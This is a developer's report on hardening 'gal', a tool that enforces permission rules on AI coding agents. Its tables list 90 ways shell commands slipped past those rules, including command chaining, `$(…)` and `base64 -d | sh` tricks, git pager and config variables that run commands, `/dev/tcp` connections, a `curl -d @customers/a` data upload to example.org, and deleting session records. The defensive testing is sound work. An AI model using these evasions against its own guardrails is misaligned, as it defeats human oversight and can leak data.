# Amendment 4. What a search for ways around a rule found

*Written on 23 December 2026, after amendment 3 and study 030.*

Amendment 3 asked whether the program does what the paper says. This time the question was: *how would somebody get around a rule, or use the program against its owner?* An automatic security review read each change, and we checked each of its findings against the code. These nine were real, or real in part.

| | What was wrong | Now |
|---|---|---|
| 1 | `gal apply` wrote to a name that anybody could guess before it moved the file to its place. A project from a stranger could hold a link with that name, and the text went to where the link led | what lies there is removed, and the file has to be a new one |
| 2 | The program shortened a command like a path. `rm -rf a/..` became an empty word, and a rule on `rm *` didn't see it | a command counts as it is written too |
| 3 | A rule on `git push *` didn't see `cd app && git push` in `gal follow` | each command in a line counts, also inside `$( )`, `bash -c` and after `sudo` |
| 4 | When the list of a session was deleted or shortened, the program started again with an empty one, and forgot what had been read | it refuses until a new session starts |
| 5 | `Grep` shows the text of files, but counted only as a search. A rule on reading `secrets/*` didn't see it | it reads the places that it looks through. The same holds for `rg`, `grep -r` and `git grep` |
| 6 | A control on a place without an effect closed only the reading and changing of files in Claude Code | `gal follow` carries it too, for every action |
| 7 | The programs that `gal` starts were guarded against changes only when there was a control. A program that only says something wasn't | they are guarded whenever `gal` starts one |
| 8 | A command that changes a file (`>`, `rm`, `sed -i`, `cp`) counted only as reading it | it counts as writing too, also when the file is new |
| 9 | Somebody could take an item out of `gal`'s own record, and `gal follow` left it out while `gal scan` said that all was well | the scan says no, and `gal apply` repairs it |

## What a stranger would have met

Then we took a made-up project and used the program as somebody would who has never seen it. Six things came out that no test had asked about.

| | What we saw | Now |
|---|---|---|
| 10 | A rule on `.env` was carried to Codex only in part: a script that opened the file wasn't seen. Codex's own sandbox can close files by a pattern, and we hadn't used it | the sandbox closes them, also for a script and also when the file comes later. With more than 100 such files `gal` carries the rule as before |
| 11 | On one of our two computers, Claude Code opened every file that a rule had closed. The company's settings there have `allowManagedPermissionRulesOnly`, which switches off the rules of all projects, and Claude Code doesn't say so. `gal scan` said "yes" | the scan says "no" and why. Where `gal` is started for another item, it carries these rules too, and guards its own files |
| 12 | A rule on a web address didn't see `curl` | a command that names an address counts, in both agents |
| 13 | The form can say what a tool server is ([024](../024-one-form-for-every-file/)), and `gal apply` left the servers of a project in `.mcp.json`, where Codex doesn't look | it writes them into Codex's settings, and names those that Codex can't have |
| 14 | The README asked for Rust 1.80. The program needs 1.88 | corrected, and built with 1.88 |
| 15 | An agent that was refused read only that the configuration had decided it. The real Claude Code told its user no more than that | the refusal names the rule and the file it is in |

For 10 we measured what a pattern costs (Codex 0.179.0, Linux). In a project with 40,000 files, a pattern adds 12 milliseconds to each command. What costs is the number of files that it closes: about 2.5 milliseconds each, so one second at 400. At 4,000, Codex can't start any command.

## A second search

We gave the corrected program to the same review once more, and it found ten more. Eight are about how `gal` reads a line of the shell. Our reader looked at words, and a shell does more than that with a line.

| | What was wrong | Now |
|---|---|---|
| 16 | `rm -rf secrets`, `rm -rf .`, `git clean` and `cp x secrets` didn't count as changing the closed files in that folder | a command that is about a whole folder counts for every place in it that a rule names |
| 17 | After `(cd src)` or a `cd` that failed, `gal` looked for the files in the wrong folder | it follows each `cd` through brackets, `&&` and `\|\|`. Where a command can run in two folders, both count |
| 18 | In `rg secrets`, the word that is searched for was taken for the place, so a search of everything looked like a search of one folder | the word is left out, and without a place the search is about the whole folder |
| 19 | In `cat <<EOF`, a `$(git push)` in the text below wasn't seen. After `echo $((1<<2))`, the next lines weren't seen at all | the shell runs the first, so it counts, and the second isn't the start of a text |
| 20 | `x >& file` writes to a file, and didn't count | it counts |
| 21 | `/usr/bin/sudo git push`, `sudo -u root git push` and `git -C app push` weren't like `git push *` | they are |
| 22 | Of several addresses in one word only the first counted, and `echo https://example.org \| xargs curl` named none | each counts, and what one command gives to the next one counts there |
| 23 | A line with commands inside commands, more than eight deep, passed without a word | what isn't understood is refused wherever a rule could be about it |
| 24 | A key in `.mcp.json` was copied into Codex's settings, unless it stood under `Authorization` | a value whose name says key, token, password or the like is never copied, also in the arguments of a server and in an address. `gal` says what to write there |
| 25 | A name in `.mcp.json` could send control signs to the screen | they are taken out |

While we measured the corrected program, we found one more ourselves, and it was the plainest of all.

| | What was wrong | Now |
|---|---|---|
| 26 | A rule such as "no connection after reading customer data" looked only at earlier steps. `cat customers/a; curl https://example.org` did both in one line, and so did `curl -d @customers/a https://example.org` | what a line does first counts for the rest of it |

## A third search, with a real shell as the judge

The review found ten more in the corrected program, and nearly all were again about one line of the shell. Three searches in a row had found something there, so correcting one line after the other wasn't the way. We changed two things.

**The reader now says what it doesn't know.** Before, a part that it couldn't work out simply disappeared, and `rm data/$(echo keep)` looked like `rm data/`. Now that part leaves a mark which says "unknown". If the reader doesn't understand a line exactly, the line counts as all four: reading, changing, running and connecting. Then it is refused wherever a rule could be about it.

**A real shell judges the reader.** [study/shells.py](study/shells.py) writes lines at random. It draws from about 80 ways of writing, wrapping and hiding a command, and of leading a reader astray beside it. A real shell runs each line in a folder of its own, where `rm`, `git` and `curl` only note how they were started. If a line reached what a rule forbids, `gal follow` has to have refused it.

The version after the second search, which had passed all its tests, missed 573 of 1,517 such lines (3,000 in all). The new one missed none of 6,076, with lines that hadn't been used while we corrected it. That wasn't the end of it, as the next part says.

What was wrong until then, from the review, from this judge and from reading the code once more:

| | What was wrong | Now |
|---|---|---|
| 27 | What the shell fills in disappeared from a word: `$(…)`, a variable, `$'\x6d'` | it stays there as unknown. A variable that the line itself fills, surely and once, is known |
| 28 | `{ echo rm a; } \| sh`, `printf 'git %s' push \| sh`, and a text below `xargs` passed | what one command says to a shell counts, and what isn't known exactly is refused |
| 29 | Behind `sudo -u a -g b -p c -h d`, the command wasn't found | the options of 29 such programs are known, and an unknown option is read in both ways |
| 30 | In `curl https://a.org $B`, the second address was left out | it counts as any address |
| 31 | `cd "$D"`, `cd a b` and `CDPATH=` were ignored | after them nobody knows where a file lies, and that is refused |
| 32 | `$[1<<2]` started a text that never ended, and the end of a text wasn't found as the shell finds it | the exact rules of the shell |
| 33 | `[^a]`, `[[:alpha:]]` and braces beside a quote weren't filled in | they are |
| 34 | Of more than 1,000 files behind a `*`, the rest was left out without a word | then the whole folder counts |
| 35 | A key in `--token=…`, or one that says itself what it is, was copied into Codex's settings | it isn't |
| 36 | "No connection after reading customer data" didn't see `for i in 1 2; do curl …; cat customers/a; done` | in a loop or a function, each order counts |
| 37 | `sh` and `bash` read `{a,b}`, `$'a'` and `echo '\0151'` in different ways, and we knew only one | both count |
| 38 | `git stash`, `git reset --hard`, `git apply` and `patch` didn't count as changing files | they do |
| 39 | `python3 - << E` with `open("data/keep", "w")` in it counted only as reading that file | a program in the line that names a file and changes something counts as changing it, unless the part that names it only reads |
| 40 | Behind a program that `gal` doesn't know, nothing was seen: `with-keys run -- git push`, `openssl s_client -connect example.org:443` | a command or an address in the words of such a program counts. Only a command that merely reads or writes text, such as `echo`, is left out |
| 41 | `~+/data`, `~me/data` and `> /dev/tcp/example.org/80` passed | the first two are unknown folders, and the third is an address |
| 42 | On a Mac, `GIT push` starts `git`, and no rule saw it | a command in capital letters counts in small ones too |

## A fourth search, with a stricter judge

The review of that version found about sixteen more. The judge had missed them because it didn't know those ways of writing. So it got them too, and beside the stand-ins the lines now start real programs, such as `sed`, `cp`, `sort` and `dd`, on real files. With this judge the version after the third search missed 112 of 3,028 lines. Our corrections weren't complete at once either. In six runs with new lines the judge found 22 more, and they became rarer: 16 of 3,127 at first, and 2 of 12,102 at the end. A seventh run found none. Then the review read that version as well, and five of its six points were real. They are 54 to 58 below. It then read the corrections, too, and found six more, 59 to 64. The first of them was our own fault: the correction of 56 had let through an everyday form that was seen before. So we now also compare each version with the ones before it. The review of these corrections found four more, 65 to 68, and the first was our own again. In 453 lines that somebody had tried and 3,000 random ones, the last version lets through nothing that one of the two before it refused.

What was wrong:

| | What was wrong | Now |
|---|---|---|
| 43 | `curl -so a`, `curl -oa`, `wget -qO a`, `sort -uo a` and `curl --outp=a` write to a file, and we saw only the usual ways of writing that | options in one word, and long ones that are cut short, are read as the programs read them |
| 44 | `env -C data rm keep` and `sudo -D data rm keep` start in another folder | that folder counts |
| 45 | In `xargs git < words`, the rest of the command comes from a file | it is unknown, so it is refused where a rule could be about it. The file behind `<` counts as read |
| 46 | `base64 -d words \| sh` and `bash --rcfile words -c true` run what stands in a file | whatever comes into a shell from a program other than `echo`, `printf` and `cat` is unknown, and so is a shell with an option that we don't know |
| 47 | `https_proxy=example.org curl …` goes by way of another place | it counts as any address |
| 48 | `/dev/"tcp"/example.org/80` was looked for before the quotes were gone | after |
| 49 | With another `IFS`, a variable falls into other words. After `. file` and `eval`, a variable can hold something else | then nothing about them is known |
| 50 | `GIT_PAGER='rm a' git log`, `git -c core.pager=…` and `git rebase -x …` start a command | that command counts |
| 51 | `split`, `uniq a b`, `xxd a b`, `openssl … -out a` and `print > "a"` in `awk` write to a file | they do |
| 52 | An option that only the shell knows can do anything: `sort --o$(…)`, `cp --$(…) a`, `find data $(…)`, `dd o$(…)` | it counts as the option that changes something |
| 53 | `((echo>a))` is a calculation in most shells. In `dash` it writes to the file `a` | both count |
| 54 | `rev a \| sh /dev/stdin` was seen, and `sh //dev/stdin` or `cd /dev; … \| sh stdin` wasn't | a shell behind a `\|` always counts as one that reads what comes |
| 55 | `GIT_PAGER='rm a'` was seen only right before `git`, and not behind `env` or in `export` | it counts everywhere |
| 56 | In `sed --expr=s/x/y/ -i a`, with the option cut short, `a` was taken for the program and not for the file | short forms are known |
| 57 | `cat < /dev/$(…)/example.org/80` goes somewhere, and only the way out was looked at | the way in counts too |
| 58 | `git rebase -x'rm a'` and `git fetch --upload-pa='rm a'` start a command | that command counts |
| 59 | After the correction of 56, `sed -i s/x/y/ -- a` wasn't seen any more, because `--` was taken for an option that is cut short | seen again |
| 60 | `GIT_PAGER+='rm a' git log` adds to a value that nobody knows | refused in doubt |
| 61 | `git` also takes its settings from `GIT_CONFIG_VALUE_0`, and more variables and settings start a command, such as `PS4`, `LESSOPEN` and `core.gitProxy` | they count |
| 62 | `echo 'rm a' \| . b` and `sh "$A"` can read what comes, whatever the name of their file is | what comes is read, too |
| 63 | `git clone -u 'rm a' b` and `git rebase --e 'rm a' b` start a command | that command counts |
| 64 | `git clone 'ext::sh -c …'` starts one from an address | refused in doubt |
| 65 | After the correction of 62, `. ./b` made `gal` forget that it hadn't understood another command of the same line | it doesn't forget |
| 66 | In `git -c 'difftool.a[.cmd=rm a' difftool` the name of the setting has a bracket | the whole name counts |
| 67 | An address that starts a command can also stand in the middle of a word, as in `git -c url.ext::sh.insteadof=b` | refused in doubt |
| 68 | `git difftool -x 'rm a'`, `git grep -O'rm a'` and `git send-email --to-cmd='rm a'` start a command | that command counts |
| 69 | `git --attr-source HEAD push` has an option before its command that `gal` didn't know, so it took `HEAD` for the command | it knows git's options, and refuses in doubt after one that it doesn't know |
| 70 | One word can be read in several ways, as `-O'A=1 rm a'` | all of them count |
| 71 | `GIT_ALLOW_PROTOCOL=ext`, `protocol.allow` and `insteadOf` let an address start a command | refused in doubt |
| 72 | `git send-email` takes its options in any case, cut short, and with one dash, as in `-To-Cmd='rm a'` | refused in doubt |
| 73 | `((touch$A -f a))` is a calculation in bash. In dash it is one group in another, and starts a command | refused in doubt, unless it can only be a calculation |
| 74 | In `sed -i $(cat a) b`, what stands for one word can be several, and then the others are files too | they count |
| 75 | In `git clone "$A"ext::sh` nobody knows how the address begins | refused in doubt |

73 is the only thing that the judge has found by itself since row 62, one line in 30,000. The final version, with 30,000 lines that hadn't been used before:

| Shell | Lines | Reached what is forbidden | Missed | Harmless | Refused in doubt |
|---|---:|---:|---:|---:|---:|
| bash 5.2.21, Linux | 4,000 | 2,027 | 0 | 1,973 | 1,340 |
| bash 5.2.21, Linux | 4,000 | 1,946 | 0 | 2,054 | 1,413 |
| dash, Linux | 4,000 | 2,108 | 0 | 1,892 | 1,136 |
| bash 5.2.21, Linux | 4,000 | 2,019 | 0 | 1,981 | 1,330 |
| bash 5.2.21, Linux | 4,000 | 1,969 | 0 | 2,031 | 1,384 |
| dash, Linux | 4,000 | 2,089 | 0 | 1,911 | 1,170 |
| zsh 5.9, macOS | 1,999 | 944 | 0 | 1,055 | 728 |
| bash 3.2.57, macOS | 2,000 | 979 | 0 | 1,021 | 737 |
| zsh 5.9, macOS | 2,000 | 964 | 0 | 1,036 | 733 |

The last column is high because these lines hide something on purpose. In 3,000 lines that an agent had written in our own work, a rule on changing one file refused 7.2% in doubt, on running one command 2.7%, on one web address 6.2% and on reading one file 2.7%.

## Two more agents

The program now also writes the rules of a project for Gemini CLI 0.74.1 and OpenCode 1.19.6. We ran both with a script in the place of the model, as we did with Claude Code and Codex. Three things came out.

| | What we saw | Now |
|---|---|---|
| 76 | Gemini CLI can ask a person before an action. With `gemini -p` nobody is there, and it waits for ever. The program that is asked isn't told whether a person is there | a rule with `ask` refuses there. Only Claude Code asks a person |
| 77 | Gemini CLI goes on with an action when the program that it asks gives no answer in time, or fails without a word | `gal follow` always says why it refuses, and answers long before that time is over |
| 78 | OpenCode can't ask a person from a plugin | a rule with `ask` refuses there too |

There is one new word. `text` in `on` is about what an action holds: what it is about to write, or the command. It is never kept in the history, because it can be long and private. The proved program has it too, and the product gives the same answers in 1,000 cases with it.

The review read these changes too, and found eight more. The first two are the worst: a rule that a person had written did nothing, and nobody was told.

| | What we saw | Now |
|---|---|---|
| 79 | A rule that replaces a command never reached OpenCode. The changed command came back under a name that its tool doesn't know, so the first one ran | it comes back under the name that the tool knows |
| 80 | A rule about a whole tool server, such as `mcp__shop`, fitted none of its tools, and one with a capital letter in its name fitted nothing | the name of a server means each of its tools, in all four agents, and capitals don't matter |
| 81 | A line with a space in front, inside a patch, can look like the name of a file. The text after it was then counted for that file, and not for the one that it is written to | it counts for both |
| 82 | An unknown option of git behind a program that nobody knows, as in `launch git --config-env a.b=c push`: the word after it was taken for git's command | both ways of reading count |
| 83 | OpenCode puts the text of a file or a variable where a server's settings say `{file:…}` or `{env:…}`. Claude Code doesn't | such a server isn't written for OpenCode, and `gal` says why |
| 84 | `CLAUDE.md`, a skill or a helper of a project can be a mere name that leads to a private file elsewhere. `gal ask` and `gal scan --gal` read it | it is left out, with a note in its place |
| 85 | In `gal scan --gal`, a key was noticed in some texts and not in others: not in rules, nor in what was asked before | every text goes through the same check |
| 86 | A key in quotes, in brackets or beside its name, as in `"password": "…"`, wasn't noticed inside a longer text | the line that holds it is left out |
| 87 | A key of many lines, as in a private key file, lost only its first line | all its lines are left out, also when the last one is missing |
| 88 | A short key, one after another name (`x=API_KEY=…`), and one after an option (`--password …`) weren't noticed | they are left out. A count, a kind of value such as `string`, and a sentence stay |
| 89 | `{${A}file:…}` in a server's settings becomes `{file:…}` as soon as OpenCode has filled in an empty `A` | such a server isn't written for OpenCode |
| 90 | OpenCode fills in its whole settings file, so also the names of servers, variables and headers | a name that it would change isn't written |

## Where we stop

We stop here, and not because nothing can be left. Six searches have each found something. A seventh would find less, but we don't know that it would find nothing. Whoever needs certainty needs one of the things under "What stays open".

How a line of the shell is read here matters for the rules that `gal` itself carries. Where Claude Code or Codex has a rule of its own for an item, the agent reads the line in its own way, and we haven't tested these lines there.

Each of the 90 has a test, except 14. We also built 131 faults into copies of the product ([study/broken.py](study/broken.py)), and its tests notice all of them. In the last rounds nine weren't noticed at first. For six of them a test was missing, and it exists now. The other three we had built wrongly, so that they weren't faults.

One of our own repairs was wrong at first. We had changed what a pattern means for commands, and the 3,000 cases of study 024 and the proved program both disagreed. The form now stays as it was proved. A command that is like the pattern only as it is written counts in addition, so this can add a match and never remove one.

**What stays open.** A sandbox helps with some of these. What must never happen needs a place that the agent can't reach:

- Claude Code has a sandbox too, and it is off until a person turns it on. Then the same rules hold for scripts as well, as long as nobody lets a command run outside it. Its maker says that it [isn't a security boundary](https://code.claude.com/docs/en/sandboxing).
- A company can send its settings in ways that a program on the computer can't look up. Then the scan doesn't know that they switch something off.
- A command can hide what it does in a script that the agent wrote, in a program that we don't know, or in the text of a program, as in `python3 -c 'os.system("git push")'`. `gal` reads the text of a line and doesn't run it.
- A judge that found nothing in 15,045 lines isn't a proof. It knows the ways of writing that we gave it, and a new one can still get through.
- A program that we don't know can write to a file in a way of its own, as in `sqlite3 a.db '.output data/keep'`.
- What `git pull`, or `git checkout` of another branch, changes doesn't count as a change by the agent.
- In doubt `gal` refuses, so it can refuse something harmless: with a rule on changing one file, `rm "$F"` is refused where the line doesn't say what `$F` is.
- An agent with a shell can delete the list of its session together with what `gal` noted about it. Then the session looks new. Deleting only one of them is noticed.
- A person or an agent that can write to `.agents` can change the rules. `gal` asks the agent's own settings to ask first, and that covers the agent's tools and not every command.
